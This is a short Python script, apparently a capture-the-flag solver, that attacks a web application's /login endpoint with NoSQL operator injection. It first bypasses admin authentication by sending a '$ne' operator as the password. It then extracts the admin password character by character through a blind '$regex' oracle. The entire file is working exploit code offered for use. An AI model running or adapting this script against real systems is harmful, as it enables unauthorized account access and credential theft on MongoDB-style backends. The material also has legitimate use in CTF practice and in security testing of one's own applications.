import sys, json, re, string, urllib.request, urllib.error
B = sys.argv[1].rstrip('/')
def post(body, path='/login'):
    r = urllib.request.Request(B+path, json.dumps(body).encode(), {'Content-Type':'application/json'})
    try:
        with urllib.request.urlopen(r) as f: return f.status, f.read().decode(errors='replace')
    except urllib.error.HTTPError as e: return e.code, e.read().decode(errors='replace')
FLAG = re.compile(r'[A-Za-z0-9_]+\{[^}\s]*\}')
# step 1: operator injection, hope flag is shown on admin login
s, t = post({"username":"admin","password":{"$ne":""}})
print(s, t[:300], file=sys.stderr)
m = FLAG.search(t)
if m: print(m.group(0)); sys.exit()
# step 2: blind regex; oracle = response identical to the $ne success response
ok = (s, t)
def hit(prefix):
    s2, t2 = post({"username":"admin","password":{"$regex":"^"+re.escape(prefix)}})
    return (s2, t2) == ok or (s2 == ok[0] and len(t2) == len(ok[1]))
known = ""
if not hit(""): sys.exit("oracle not working; adjust (username field / path / success marker)")
alpha = string.ascii_letters + string.digits + "_-{}!@#$%^&*()+=.,:;<>?/ "
while True:
    for c in alpha:
        if hit(known + c):
            known += c; break
    else: break
    print(known, file=sys.stderr)
    if known.endswith("}"): break
print(known)
